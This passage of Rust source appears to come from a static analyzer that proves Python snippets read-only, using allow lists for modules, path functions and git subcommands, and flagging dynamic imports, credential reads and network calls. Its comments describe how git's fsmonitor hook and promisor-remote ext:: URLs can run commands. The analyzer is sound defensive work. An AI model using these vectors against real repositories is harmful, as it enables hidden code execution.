    "hexdigest",
    "isoformat",
    "strftime",
];

/// The members a read-only body may read without calling them.
const READ_ONLY_DATA: &[&str] = &[
    "name",
    "stem",
    "suffix",
    "suffixes",
    "parent",
    "parts",
    "st_size",
    "st_mtime",
    "st_mtime_ns",
    "st_mode",
    "st_nlink",
    "st_ino",
    "st_dev",
    "utc",
    "returncode",
    "stdout",
    "stderr",
];

#[derive(Debug)]
enum ReadOnlyImport {
    Module(String),
    /// A function or class of a module: the module and the member.
    Callable(String, String),
    /// A [`ReadOnlyMember::Namespace`] of a module (`from os import path`):
    /// never called and never a value; only its listed functions.
    Namespace(String, String),
    Data,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ReadOnlyMember {
    Call,
    Data,
    /// A namespace of functions (`os.path`): only its listed functions are
    /// named through it; it is never called and never a value itself.
    Namespace,
}

/// The modules a read-only body may import: the ones
/// [`python_runs_no_process`] admits, without `io`, `csv` (both can name a
/// file to write), `functools`, `typing`, `dataclasses` and `enum`, plus
/// `subprocess` (checked by [`ReadOnlyProof::read_only_subprocess`]).
const READ_ONLY_MODULES: &[&str] = &[
    "sys",
    "json",
    "re",
    "collections",
    "hashlib",
    "textwrap",
    "difflib",
    "itertools",
    "string",
    "math",
    "datetime",
    "time",
    "base64",
    "struct",
    "copy",
    "pprint",
    "unicodedata",
    "pathlib",
    "subprocess",
    // Round 3 (a), review #16932: the path functions only
    // ([`READ_ONLY_PATH_FUNCTIONS`]); every other `os` member is refused.
    "os",
    "posixpath",
    "ntpath",
    // review #17361 (audit `48b7d64c`): `importlib.util.find_spec` with one
    // literal, dot-free name only; every other `importlib` member is refused.
    "importlib",
];

/// The functions of `os.path`, `posixpath` and `ntpath` a read-only body may
/// call. Each reads a path's text or the file system, and none writes.
const READ_ONLY_PATH_FUNCTIONS: &[&str] = &[
    "join",
    "basename",
    "dirname",
    "split",
    "splitext",
    "splitdrive",
    "normpath",
    "normcase",
    "isabs",
    "exists",
    "isfile",
    "isdir",
    "islink",
    "getsize",
    "getmtime",
    "relpath",
    "commonpath",
    "commonprefix",
    "expanduser",
    "abspath",
    "realpath",
];

/// The member of a [`READ_ONLY_MODULES`] module a read-only body may name:
/// [`no_process_module_member`]'s, plus `subprocess.check_output`/`run`,
/// `datetime.timezone`, and the path functions of `os.path` (a
/// [`ReadOnlyMember::Namespace`] of `os`, so `os.path` itself is never called
/// or a value), `posixpath` and `ntpath`.
fn read_only_module_member(module: &str, member: &str) -> Option<ReadOnlyMember> {
    match (module, member) {
        ("subprocess", "check_output" | "run") => Some(ReadOnlyMember::Call),
        ("subprocess", "PIPE" | "DEVNULL" | "STDOUT") => Some(ReadOnlyMember::Data),
        ("subprocess", _) => None,
        ("os", "path") => Some(ReadOnlyMember::Namespace),
        ("os", _) => None,
        ("importlib", "util") => Some(ReadOnlyMember::Namespace),
        ("importlib", _) => None,
        ("posixpath" | "ntpath", function) if READ_ONLY_PATH_FUNCTIONS.contains(&function) => {
            Some(ReadOnlyMember::Call)
        }
        ("posixpath" | "ntpath", _) => None,
        ("datetime", "timezone") => Some(ReadOnlyMember::Data),
        _ if READ_ONLY_MODULES.contains(&module) => {
            match no_process_module_member(module, member)? {
                NoProcessImport::Callable(_) => Some(ReadOnlyMember::Call),
                NoProcessImport::Data => Some(ReadOnlyMember::Data),
                NoProcessImport::Module(_) => None,
            }
        }
        _ => None,
    }
}

/// A class method a read-only body may call: `Path.home()` and the
/// `datetime`/`date` constructors. `Path.write_text(…)` and every other
/// method called on the class are outside the proof (review #16061).
fn read_only_class_method(module: &str, class: &str, method: &str) -> bool {
    // `os.path`, read as a class of `os` ([`read_only_module_member`]).
    if (module, class) == ("os", "path") {
        return READ_ONLY_PATH_FUNCTIONS.contains(&method);
    }
    // Its one argument is checked at the call
    // ([`ReadOnlyProof::literal_top_level_module`]).
    if (module, class) == ("importlib", "util") {
        return method == "find_spec";
    }
    matches!(
        (module, class, method),
        ("pathlib", "Path", "home")
            | (
                "datetime",
                "datetime",
                "now" | "fromtimestamp" | "fromisoformat"
            )
            | (
                "datetime",
                "date",
                "today" | "fromtimestamp" | "fromisoformat"
            )
    )
}

/// The argv a cleared body may run: `git`, any number of `-C <folder>`, then
/// `rev-parse` or `merge-base`. Neither runs a repository's `core.fsmonitor`
/// program, while `git ls-files` and `git status` do (review #16063, measured
/// on git 2.53.0), so neither of those is here.
///
/// After the subcommand only [`read_only_git_word`]s (review #16077): a word
/// that names an object by its id makes git fetch an absent object from a
/// promisor remote, whose `ext::` URL runs a command (measured on git
/// 2.53.0 for `merge-base <40 hex digits> HEAD` and `rev-parse
/// <40 hex digits>^{commit}`).
fn read_only_argv(argv: &[String]) -> bool {
    let [program, rest @ ..] = argv else {
        return false;
    };
    if program != "git" {
        return false;
    }
    let mut rest = rest;
    while let [flag, _, tail @ ..] = rest {
        if flag != "-C" {
            break;
        }
        rest = tail;
    }
    let [subcommand, words @ ..] = rest else {
        return false;
    };
    matches!(subcommand.as_str(), "rev-parse" | "merge-base")
        && words.iter().all(|word| read_only_git_word(word))
}

/// A word after `rev-parse` or `merge-base` that names no object by its id
/// (review #16077): a listed option that takes no value, or a ref name (`HEAD`
/// among them) of letters, digits, `-`, `_`, `.` and `/` that starts with a
/// letter or digit, has no `..`, is not all hex digits (an abbreviated id)
/// and has no `-g` before a hex digit (`git describe` output, which git
/// reads as an abbreviated id). Any other revision syntax (`^`, `~`, `:`,
/// `@`, `{`) is refused with its characters.
fn read_only_git_word(word: &str) -> bool {
    const OPTIONS: [&str; 6] = [
        "--short",
        "--abbrev-ref",
        "--verify",
        "--show-toplevel",
        "--git-dir",
        "--is-inside-work-tree",
    ];
    if OPTIONS.contains(&word) {
        return true;
    }
    let bytes = word.as_bytes();
    bytes.first().is_some_and(u8::is_ascii_alphanumeric)
        && bytes
            .iter()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.' | b'/'))
        && !word.contains("..")
        && !bytes.iter().all(u8::is_ascii_hexdigit)
        && !bytes
            .windows(3)
            .any(|three| three[0] == b'-' && three[1] == b'g' && three[2].is_ascii_hexdigit())
}

/// The imports at the top of a read-only body, by the name each binds. As
/// [`no_process_import_preamble`], with [`read_only_module_member`]'s list.
fn read_only_import_preamble(tokens: &[Token]) -> Option<(HashMap<String, ReadOnlyImport>, usize)> {
    let mut imports = HashMap::new();
    let mut at = 0;
    loop {
        while tokens
            .get(at)
            .is_some_and(|token| token.kind == TokenKind::Newline || token.text == ";")
        {
            at += 1;
        }
        if !tokens.get(at).is_some_and(|token| {
            token.kind == TokenKind::Identifier && matches!(token.text.as_str(), "import" | "from")
        }) {
            return Some((imports, at));
        }
        let from = token_is(tokens, at, "from");
        at += 1;
        let module = if from {
            let module = tokens.get(at)?;
            if module.kind != TokenKind::Identifier || !token_is(tokens, at + 1, "import") {
                return None;
            }
            at += 2;
            Some(module.text.as_str())
        } else {
            None
        };
        loop {
            let name = tokens.get(at)?;
            if name.kind != TokenKind::Identifier {
                return None;
            }
            let mut imported = match module {
                Some(module) => match read_only_module_member(module, &name.text)? {
                    ReadOnlyMember::Call => {
                        ReadOnlyImport::Callable(module.to_owned(), name.text.clone())
                    }
                    ReadOnlyMember::Data => ReadOnlyImport::Data,
                    ReadOnlyMember::Namespace => {
                        ReadOnlyImport::Namespace(module.to_owned(), name.text.clone())
                    }
                },
                None if READ_ONLY_MODULES.contains(&name.text.as_str()) => {
                    ReadOnlyImport::Module(name.text.clone())
                }
                None => return None,
            };
            at += 1;
            // `import importlib.util` / `import os.path`: a listed namespace
            // of the module, one level deep. Unaliased it binds the module
            // (Python binds the first name); `as u` binds the namespace.
            let mut namespace = None;
            if module.is_none() && token_is(tokens, at, ".") {
                let member = tokens.get(at + 1)?;
                if member.kind != TokenKind::Identifier
                    || read_only_module_member(&name.text, &member.text)
                        != Some(ReadOnlyMember::Namespace)
                {
                    return None;
                }
                namespace = Some(member.text.clone());
                at += 2;
            }
            let alias = if token_is(tokens, at, "as") {
                if let Some(member) = namespace {
                    imported = ReadOnlyImport::Namespace(name.text.clone(), member);
                }
                at += 1;
                let alias = tokens.get(at)?;
                if alias.kind != TokenKind::Identifier {
                    return None;
                }
                at += 1;
                &alias.text
            } else {
                &name.text
            };
            if imports.insert(alias.clone(), imported).is_some() {
                return None;
            }
            if token_is(tokens, at, ",") {
                at += 1;
            } else if tokens
                .get(at)
                .is_none_or(|token| token.kind == TokenKind::Newline || token.text == ";")
            {
                break;
            } else {
                return None;
            }
        }
    }
}

/// Whether the token at `index` is the symbol `text` (never a string with
/// that text).
fn symbol_is(tokens: &[Token], index: usize, text: &str) -> bool {
    tokens
        .get(index)
        .is_some_and(|token| token.kind == TokenKind::Symbol && token.text == text)
}

/// review #16073 (fix (a)): only the statement shapes whose bindings
/// [`read_only_bindings`] counts. A name before a depth-0 `=`, `+=` or `-=`
/// starts its statement or follows another `=` (no tuple, starred or
/// annotated target: `p, q = …`, `p, *r = …`, `p: q = …`); a depth-0 `:` is
/// only the one colon of an `if`, `elif`, `else`, `while`, `for` or `with`
/// header, after which the inline suite is a statement of its own (so
/// `x: p = …` is refused, and `bind_constants` takes no other colon as a
/// statement start); `as` is followed by one plain name, then `:` or `,`
/// (no `as (a, p)`).
fn read_only_statements(tokens: &[Token], prefix_end: usize) -> bool {
    const HEADERS: [&str; 6] = ["if", "elif", "else", "while", "for", "with"];
    let mut depth = 0usize;
    let mut start = prefix_end;
    let mut header = false;
    for at in prefix_end..tokens.len() {
        let token = &tokens[at];
        if at == start {
            header = token.kind == TokenKind::Identifier && HEADERS.contains(&token.text.as_str());
        }
        match token.kind {
            TokenKind::Newline if depth == 0 => start = at + 1,
            TokenKind::Symbol => match token.text.as_str() {
                "(" | "[" | "{" => depth += 1,
                ")" | "]" | "}" => depth = depth.saturating_sub(1),
                ";" if depth == 0 => start = at + 1,
                ":" if depth == 0 => {
                    if !header {
                        return false;
                    }
                    start = at + 1;
                }
                "=" | "+=" | "-=" if depth == 0 => {
                    let chained = at >= 2 && symbol_is(tokens, at - 2, "=");
                    if at == 0 || (at - 1 != start && !chained) {
                        return false;
                    }
                }
                _ => {}
            },
            TokenKind::Identifier if token.text == "as" => {
                let plain = tokens
                    .get(at + 1)
                    .is_some_and(|name| name.kind == TokenKind::Identifier);
                if !plain || !(symbol_is(tokens, at + 2, ":") || symbol_is(tokens, at + 2, ",")) {
                    return false;
                }
            }
            _ => {}
        }
    }
    true
}

/// How many times a read-only body binds each name: a statement or keyword
/// `=`, `+=` or `-=`, a `with … as`, and every target of a `for` (a
/// statement, a comprehension or a generator; review #16061). A body that
/// binds an import, a builtin or a keyword is outside the proof.
fn read_only_bindings<'a>(
    tokens: &'a [Token],
    prefix_end: usize,
    imports: &HashMap<String, ReadOnlyImport>,
) -> Option<HashMap<&'a str, usize>> {
    fn bind<'a>(
        bound: &mut HashMap<&'a str, usize>,
        imports: &HashMap<String, ReadOnlyImport>,
        name: &'a str,
    ) -> Option<()> {
        if imports.contains_key(name)
            || READ_ONLY_BUILTINS.contains(&name)
            || READ_ONLY_KEYWORDS.contains(&name)
        {
            return None;
        }
        *bound.entry(name).or_default() += 1;
        Some(())
    }

    let mut bound = HashMap::new();
    let mut at = prefix_end;
    while at < tokens.len() {
        let token = &tokens[at];
        at += 1;
        if token.kind != TokenKind::Identifier {
            continue;
        }
        if token.text == "for" {
            // Every name up to the matching `in` is a loop target.
            loop {
                let target = tokens.get(at)?;
                at += 1;
                match target.kind {
                    TokenKind::Identifier if target.text == "in" => break,
                    TokenKind::Identifier => bind(&mut bound, imports, &target.text)?,
                    TokenKind::Symbol
                        if matches!(target.text.as_str(), "," | "(" | ")" | "[" | "]") => {}
                    _ => return None,
                }
            }
            continue;
        }
        let index = at - 1;
        let assigned = ["=", "+=", "-="]
            .iter()
            .any(|symbol| symbol_is(tokens, at, symbol));
        let named = index > prefix_end
            && tokens[index - 1].kind == TokenKind::Identifier
            && tokens[index - 1].text == "as";
        if assigned || named {
            bind(&mut bound, imports, &token.text)?;
        }
    }
    Some(bound)
}

/// A plain string literal a path may hold: not empty, not starting with `~`
/// (Python does not expand it), with no control character.
fn literal_path(tokens: &[Token], range: Range<usize>) -> Option<String> {
    single_string(tokens, range).filter(|value| {
        !value.is_empty() && !value.starts_with('~') && !value.chars().any(char::is_control)
    })
}

/// The context of [`python_proved_write_targets`]: the tokens, their pairs,
/// the imports and the names bound to a constant path.
struct ReadOnlyProof<'a> {
    tokens: &'a [Token],
    pairs: &'a [Option<usize>],
    imports: &'a HashMap<String, ReadOnlyImport>,
    constants: HashMap<String, String>,
}

/// What a `.member` is read on.
enum MemberRoot<'a> {
    /// An imported module.
    Module(&'a str),
    /// An imported class or function of a module (its module and name),
    /// under any import name.
    Class(&'a str, &'a str),
    /// Any other value, imported data (`timezone`) included.
    Value,
}

impl<'a> ReadOnlyProof<'a> {
    /// Bind each name the body binds exactly once, by a statement
    /// `name = <constant path>`, to that path, in text order.
    fn bind_constants(&mut self, prefix_end: usize, bound: &HashMap<&str, usize>) {
        let tokens = self.tokens;
        let mut depth = 0usize;
        let depths: Vec<usize> = tokens
            .iter()
            .map(|token| {
                if token.kind == TokenKind::Symbol {
                    match token.text.as_str() {
                        "(" | "[" | "{" => {
                            depth += 1;
                            return depth - 1;
                        }
                        ")" | "]" | "}" => depth = depth.saturating_sub(1),
                        _ => {}
                    }
                }
                depth
            })
            .collect();
        for at in prefix_end..tokens.len() {
            let token = &tokens[at];
            if token.kind != TokenKind::Identifier
                || bound.get(token.text.as_str()) != Some(&1)
                || !symbol_is(tokens, at + 1, "=")
                || depths[at] != 0
            {
                continue;
            }
            let starts_statement = at == prefix_end
                || tokens[at - 1].kind == TokenKind::Newline
                || symbol_is(tokens, at - 1, ";")
                || symbol_is(tokens, at - 1, ":");
            if !starts_statement {
                continue;
            }
            let end = (at + 2..tokens.len())
                .find(|&index| {
                    tokens[index].kind == TokenKind::Newline
                        || (depths[index] == 0 && symbol_is(tokens, index, ";"))
                })
                .unwrap_or(tokens.len());
            if let Some(path) = self.constant_path(at + 2..end) {
                self.constants.insert(token.text.clone(), path);
            }
        }
    }

    /// What the member after the `.` that follows `root` is read on.
    fn member_root(&self, root: usize) -> MemberRoot<'a> {
        let (tokens, imports) = (self.tokens, self.imports);
        let token = &tokens[root];
        if token.kind != TokenKind::Identifier {
            return MemberRoot::Value;
        }
        if root == 0 || !symbol_is(tokens, root - 1, ".") {
            return match imports.get(&token.text) {
                Some(ReadOnlyImport::Module(module)) => MemberRoot::Module(module),
                Some(
                    ReadOnlyImport::Callable(module, name)
                    | ReadOnlyImport::Namespace(module, name),
                ) => MemberRoot::Class(module, name),
                Some(ReadOnlyImport::Data) | None => MemberRoot::Value,
            };
        }
        // `module.Class.member`, where the module is not itself a member.
        let Some(module_at) = root.checked_sub(2) else {
            return MemberRoot::Value;
        };
        if module_at > 0 && symbol_is(tokens, module_at - 1, ".") {
            return MemberRoot::Value;
        }
        match imports.get(&tokens[module_at].text) {
            Some(ReadOnlyImport::Module(module))
                if tokens[module_at].kind == TokenKind::Identifier
                    && matches!(
                        read_only_module_member(module, &token.text),
                        Some(ReadOnlyMember::Call | ReadOnlyMember::Namespace)
                    ) =>
            {
                MemberRoot::Class(module, &token.text)
            }
            _ => MemberRoot::Value,
        }
    }

    /// Where the primary expression that ends just before `end` starts: a
    /// name or a parenthesized group, with its attributes, calls and
    /// subscripts. `None` for a literal receiver.
    fn primary_start(&self, end: usize) -> Option<usize> {
        let tokens = self.tokens;
        let mut at = end.checked_sub(1)?;
        loop {
            let token = &tokens[at];
            let start = match token.kind {
                TokenKind::Identifier => at,
                TokenKind::Symbol if matches!(token.text.as_str(), ")" | "]") => self.pairs[at]?,
                _ => return None,
            };
            let Some(before) = start.checked_sub(1) else {
                return Some(start);
            };
            let previous = &tokens[before];
            if previous.kind == TokenKind::Symbol && previous.text == "." {
                at = before.checked_sub(1)?;
            } else if start != at
                && (previous.kind == TokenKind::Identifier
                    || (previous.kind == TokenKind::Symbol
                        && matches!(previous.text.as_str(), ")" | "]")))
            {
                // A call or a subscript of what comes before.
                at = before;
            } else {
                return Some(start);
            }
        }
    }

    /// The constant path `range` folds to, as Python builds it: one operand
    /// ([`Self::path_operand`]), then `/` joins with further operands or
    /// plain string literals, where an absolute right side replaces the
    /// left. `None` for anything else.
    fn constant_path(&self, range: Range<usize>) -> Option<String> {
        let parts = self.split_top_level(range, "/")?;
        let (first, rest) = parts.split_first()?;
        let mut path = self.path_operand(first.clone())?;
        for part in rest {
            let right = match self.path_operand(part.clone()) {
                Some(right) => right,
                None => literal_path(self.tokens, part.clone())?,
            };
            path = if right.starts_with('/') || right == "~" || right.starts_with("~/") {
                right
            } else {
                format!("{}/{right}", path.trim_end_matches('/'))
            };
        }
        Some(path)
    }

    /// A path operand: `Path('…')` or `Path(<constant path>)` with exactly
    /// one argument, `Path.home()` (as `~`), a name bound to a constant
    /// path, or a parenthesized constant path. A loop variable, a name bound
    /// twice, an f-string, `.joinpath(…)`, `.parent` and two constructor
    /// arguments are not one (review #16061).
    fn path_operand(&self, range: Range<usize>) -> Option<String> {
        let tokens = self.tokens;
        let inner = trim_parentheses(tokens, self.pairs, range.clone());
        if inner != range {
            return self.constant_path(inner);
        }
        if range.len() == 1 && tokens[range.start].kind == TokenKind::Identifier {
            return self.constants.get(&tokens[range.start].text).cloned();
        }
        let close = range.end.checked_sub(1)?;
        if range.is_empty() || !symbol_is(tokens, close, ")") {
            return None;
        }
        let open = self.pairs[close]?;
        let callee = range.start..open;
        if callee.is_empty() {
            return None;
        }
        let arguments = open + 1..close;
        // One argument only: a top-level comma belongs to no operand, so
        // `Path('/safe', p)` folds to nothing.
        if self.is_path_class(callee.clone()) {
            return literal_path(tokens, arguments.clone())
                .or_else(|| self.constant_path(arguments));
        }
        let home = callee.len() >= 3
            && arguments.is_empty()
            && token_is(tokens, callee.end - 1, "home")
            && symbol_is(tokens, callee.end - 2, ".")
            && self.is_path_class(callee.start..callee.end - 2);
        home.then(|| "~".to_owned())
    }

    /// Whether `range` is exactly the `pathlib.Path` class, under any import
    /// name (`Path`, `P` from `… import Path as P`, `pathlib.Path`,
    /// `pl.Path`).
    fn is_path_class(&self, range: Range<usize>) -> bool {
        match self.tokens.get(range) {
            Some([name]) => {
                name.kind == TokenKind::Identifier
                    && matches!(
                        self.imports.get(&name.text),
                        Some(ReadOnlyImport::Callable(module, class))
                            if module == "pathlib" && class == "Path"
                    )
            }
            Some([module, dot, class]) => {
                module.kind == TokenKind::Identifier
                    && dot.kind == TokenKind::Symbol
                    && dot.text == "."
                    && class.kind == TokenKind::Identifier
                    && class.text == "Path"
                    && matches!(
                        self.imports.get(&module.text),
                        Some(ReadOnlyImport::Module(name)) if name == "pathlib"
                    )
            }
            _ => false,
        }
    }

    /// `range` split on the symbol `separator` outside nested delimiters.
    /// `None` when a part is empty.
    fn split_top_level(&self, range: Range<usize>, separator: &str) -> Option<Vec<Range<usize>>> {
        let mut parts = Vec::new();
        let mut start = range.start;
        let mut at = range.start;
        while at < range.end {
            if let Some(close) = self.pairs[at].filter(|close| *close > at) {
                at = close + 1;
            } else if symbol_is(self.tokens, at, separator) {
                parts.push(start..at);
                at += 1;
                start = at;
            } else {
                at += 1;
            }
        }
        parts.push(start..range.end);
        parts.iter().all(|part| !part.is_empty()).then_some(parts)
    }

    /// The arguments of the call whose `(` is at `open`.
    fn arguments(&self, open: usize) -> Option<Vec<Range<usize>>> {
        let close = self.pairs.get(open).copied().flatten()?;
        if close == open + 1 {
            return Some(Vec::new());
        }
        self.split_top_level(open + 1..close, ",")
    }

    fn is_keyword_argument(&self, argument: &Range<usize>) -> bool {
        argument.len() >= 3
            && self.tokens[argument.start].kind == TokenKind::Identifier
            && symbol_is(self.tokens, argument.start + 1, "=")
    }

    /// The rules of `no_process_call_arguments` for a call of `name` whose
    /// `(` is at `open`, telling an unpacking `*` symbol from a `'*'` string
    /// (`glob('*')`, audit `e92b43e1`): no unpacking, a named `encoding`
    /// only as a literal UTF-8 or ASCII name (a codec lookup can import
    /// code), and no positional encoding for `open`, `read_text` or `str`.
    fn call_arguments_ok(&self, name: &str, open: usize) -> bool {
        let Some(arguments) = self.arguments(open) else {
            return false;
        };
        let mut positional = 0;
        for argument in &arguments {
            let first = &self.tokens[argument.start];
            if first.kind == TokenKind::Symbol && matches!(first.text.as_str(), "*" | "**") {
                return false;
            }
            if !self.is_keyword_argument(argument) {
                positional += 1;
            } else if first.text == "encoding"
                && !(argument.len() == 3
                    && (single_string(self.tokens, argument.start + 2..argument.end).is_some_and(
                        |name| matches!(name.as_str(), "utf-8" | "utf8" | "utf_8" | "ascii"),
                    ) || token_is(self.tokens, argument.start + 2, "None")))
            {
                return false;
            }
        }
        match name {
            "open" => positional <= 2,
            "read_text" => positional == 0,
            "write_text" | "str" | "bytes" | "bytearray" => positional <= 1,
            _ => true,
        }
    }

    /// `importlib.util.find_spec(…)` whose `(` is at `open` (review #17361,
    /// audit `48b7d64c`): exactly one positional argument, a plain string
    /// literal naming a top-level module (`'json5'`), so no parent package is
    /// imported and no module code runs. A dotted name imports its parent
    /// package (its `__init__` runs), so it is refused, as are a variable,
    /// an f-string, bytes, an escaped dot (the name is checked decoded) and
    /// `package=`. The finders and path
    /// hooks the lookup consults (`sys.meta_path`, including ones a `.pth`
    /// file installs) are the interpreter's, not the body's: `import json`,
    /// already in the proof, consults the same ones and then runs the
    /// module too (review #17386).
    fn literal_top_level_module(&self, open: usize) -> bool {
        let Some(arguments) = self.arguments(open) else {
            return false;
        };
        let [argument] = arguments.as_slice() else {
            return false;
        };
        // A keyword argument (`name='x'`) is not a single string, so
        // `single_string` refuses it (mutant f3 was equivalent).
        single_string(self.tokens, argument.clone()).is_some_and(|name| {
            name.starts_with(|first: char| first.is_ascii_alphabetic() || first == '_')
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        })
    }

    fn positional_count(&self, open: usize) -> Option<usize> {
        Some(
            self.arguments(open)?
                .iter()
                .filter(|argument| !self.is_keyword_argument(argument))
                .count(),
        )
    }

    /// Whether the `open` call whose `(` is at `open` only reads: no mode,
    /// or a literal `r`, `rb` or `rt` as positional argument `mode_index` or
    /// `mode=`, never `+`, `w`, `a` or `x`. No other argument writes: an
    /// `opener` would need a callable value, which no value of the proof is.
    fn read_mode_only(&self, open: usize, mode_index: usize) -> bool {
        let Some(arguments) = self.arguments(open) else {
            return false;
        };
        let mut mode = None;
        let mut positional = 0;
        for argument in arguments {
            if self.is_keyword_argument(&argument) {
                if self.tokens[argument.start].text == "mode" {
                    mode = Some(argument.start + 2..argument.end);
                }
            } else {
                if positional == mode_index {
                    mode = Some(argument);
                }
                positional += 1;
            }
        }
        mode.is_none_or(|mode| {
            single_string(self.tokens, mode)
                .is_some_and(|mode| matches!(mode.as_str(), "r" | "rb" | "rt"))
        })
    }

    /// Whether the `subprocess` call whose `(` is at `open` runs a constant
    /// argv [`read_only_argv`] accepts: one positional list whose items fold
    /// to constants (a string literal, a constant path, or `str(…)` of one),
    /// and only the keywords `text`, `check` and `capture_output`, each
    /// `True` or `False` (never `cwd`, `env`, `shell`, `executable` or
    /// `input`).
    fn read_only_subprocess(&self, open: usize) -> bool {
        let Some(arguments) = self.arguments(open) else {
            return false;
        };
        let mut argv = None;
        for argument in arguments {
            if self.is_keyword_argument(&argument) {
                let flag = matches!(
                    &self.tokens[argument.start + 2..argument.end],
                    [value] if value.kind == TokenKind::Identifier
                        && matches!(value.text.as_str(), "True" | "False")
                );
                if !flag
                    || !matches!(
                        self.tokens[argument.start].text.as_str(),
                        "text" | "check" | "capture_output"
                    )
                {
                    return false;
                }
            } else if argv.replace(argument).is_some() {
                return false;
            }
        }
        let Some(list) = argv else {
            return false;
        };
        if !symbol_is(self.tokens, list.start, "[") || self.pairs[list.start] != Some(list.end - 1)
        {
            return false;
        }
        let Some(items) = self.split_top_level(list.start + 1..list.end - 1, ",") else {
            return false;
        };
        items
            .into_iter()
            .map(|item| self.argv_word(item))
            .collect::<Option<Vec<_>>>()
            .is_some_and(|argv| read_only_argv(&argv))
    }

    /// One constant argv item: a string literal, a constant path, or
    /// `str(<constant path>)`.
    fn argv_word(&self, range: Range<usize>) -> Option<String> {
        if let Some(word) = single_string(self.tokens, range.clone()) {
            return Some(word);
        }
        let tokens = self.tokens;
        if range.len() > 3
            && tokens[range.start].kind == TokenKind::Identifier
            && tokens[range.start].text == "str"
            && symbol_is(tokens, range.start + 1, "(")
            && self.pairs[range.start + 1] == Some(range.end - 1)
        {
            return self.constant_path(range.start + 2..range.end - 1);
        }
        self.constant_path(range)
    }
}

/// Recognize a deliberately small text-edit subset for the bare-chmod guard.
/// Values originate in literals, prior bindings, or builtin open/read results;
/// only open and read/write/index/replace calls are admitted. This does not
/// classify arbitrary Python or make file writes safe. Unsupported syntax,
/// unknown calls, imports and incomplete tokenization retain the old fallback.
pub(crate) fn python_is_bounded_text_edit(source: &str) -> bool {
    let tokenized = tokenize(source);
    if tokenized.limit.is_some() {
        return false;
    }
    let mut bindings = HashSet::new();
    for statement in tokenized
        .tokens
        .split(|token| token.kind == TokenKind::Newline)
    {
        if statement.is_empty() {
            continue;
        }
        // Multiline expressions are outside this subset; triple-quoted data
        // remains one String token and therefore may span physical lines.
        if pair_delimiters(statement).limit.is_some() {
            return false;
        }
        let assignment = statement.len() > 2
            && statement[0].kind == TokenKind::Identifier
            && token_is(statement, 1, "=");
        for (at, token) in statement.iter().enumerate() {
            let previous = at.checked_sub(1).and_then(|at| statement.get(at));
            match token.kind {
                TokenKind::Identifier => {
                    if token.text.contains("__")
                        || matches!(
                            token.text.as_str(),
                            "import"
                                | "from"
                                | "class"
                                | "def"
                                | "lambda"
                                | "async"
                                | "await"
                                | "yield"
                                | "global"
                                | "nonlocal"
                                | "del"
                        )
                    {
                        return false;
                    }
                    if assignment && at == 0 {
                        if token.text == "open" {
                            return false;
                        }
                    } else if previous.is_some_and(|token| token.text == ".") {
                        if !matches!(token.text.as_str(), "read" | "write" | "index" | "replace")
                            || !token_is(statement, at + 1, "(")
                        {
                            return false;
                        }
                    } else if token.text == "open" {
                        if !token_is(statement, at + 1, "(") {
                            return false;
                        }
                    } else if !bindings.contains(token.text.as_str()) {
                        return false;
                    }
                }
                TokenKind::Symbol => match token.text.as_str() {
                    "=" if assignment && at == 1 => {}
                    "(" => {
                        if previous.is_some_and(|previous| match previous.kind {
                            TokenKind::Identifier => {
                                previous.text != "open"
                                    && !(at >= 2
                                        && token_is(statement, at - 2, ".")
                                        && matches!(
                                            previous.text.as_str(),
                                            "read" | "write" | "index" | "replace"
                                        ))
                            }
                            TokenKind::String | TokenKind::Number => true,
                            TokenKind::Symbol => matches!(previous.text.as_str(), ")" | "]"),
                            TokenKind::Newline => false,
                        }) {
                            return false;
                        }
                    }
                    "." => {
                        if !previous.is_some_and(|token| {
                            matches!(token.kind, TokenKind::Identifier | TokenKind::String)
                                || matches!(token.text.as_str(), ")" | "]")
                        }) {
                            return false;
                        }
                    }
                    ")" | "[" | "]" | ":" | "," | "+" | "-" => {}
                    _ => return false,
                },
                TokenKind::String | TokenKind::Number => {}
                TokenKind::Newline => return false,
            }
        }
        if assignment {
            bindings.insert(statement[0].text.as_str());
        }
    }
    true
}

/// Classify Python source using strict byte, token, and nesting bounds.
///
/// This function never executes source. Safe means only that no recognized
/// review reason was found within the examined prefix and supported patterns.
pub fn analyze_python_source(source: &str) -> PythonSourceAnalysis {
    let tokenized = tokenize(source);
    let input_bytes = source.len();
    let analyzed_bytes = tokenized.analyzed_bytes;
    let mut limit = tokenized.limit;
    let tokens = tokenized.tokens;
    let token_count = tokens.len();
    let paired = pair_delimiters(&tokens);
    if limit.is_none() {
        limit = paired.limit;
    }

    let (aliases, constants, bare_aliases) = collect_bindings(&tokens, &paired.pairs);
    let calls = collect_calls(&tokens, &paired.pairs, &aliases, &bare_aliases, &constants);
    let mut reasons = Vec::new();
    let mut credential_reads = Vec::new();
    let mut read_sites = Vec::new();
    let mut write_paths = Vec::new();
    let mut destructive_sites = Vec::new();
    let mut network_sites = Vec::new();

    if has_obvious_unbounded_loop(&tokens) {
        add_reason(&mut reasons, reason::RESOURCE_EXHAUSTION);
    }
    match assess_sequence_repetitions(&tokens, &paired.pairs) {
        ResourceAssessment::Hazard => add_reason(&mut reasons, reason::RESOURCE_EXHAUSTION),
        ResourceAssessment::Incomplete => {
            limit.get_or_insert(PythonAnalysisLimit::UnanalyzedResourceExpression);
        }
        ResourceAssessment::Clear => {}
    }

    for call in &calls {
        if is_dynamic_code_call(&call.name) {
            add_reason(&mut reasons, reason::DYNAMIC_CODE);
            if call.indirect {
                add_reason(&mut reasons, reason::CONSTANT_INDIRECTION);
            }
        }
        // H28-02: flag dynamic/obfuscated `__import__` / `importlib.import_module`
        // (while preserving plain literal `__import__('os')` and
        // `importlib.import_module('json')` safe controls).
        if matches!(
            call.name.as_str(),
            "__import__" | "builtins.__import__" | "importlib.import_module"
        ) {
            let plain_literal = call
                .args
                .first()
                .and_then(|first| plain_literal_import_name(&tokens, first.clone()));
            match plain_literal.as_deref() {
                None => {
                    add_reason(&mut reasons, reason::DYNAMIC_CODE);
                    add_reason(&mut reasons, reason::CONSTANT_INDIRECTION);
                }
                Some("ctypes" | "marshal" | "pickle" | "_pickle" | "runpy") => {
                    add_reason(&mut reasons, reason::DYNAMIC_CODE);
                }
                Some(_) => {}
            }
        }
        // H28-02: flag unresolved `getattr(receiver, attr)` where either the
        // receiver or the attribute name cannot be resolved statically.
        if matches!(call.name.as_str(), "getattr" | "builtins.getattr") && call.args.len() >= 2 {
            let modules = module_expressions(
                &tokens,
                &paired.pairs,
                &aliases,
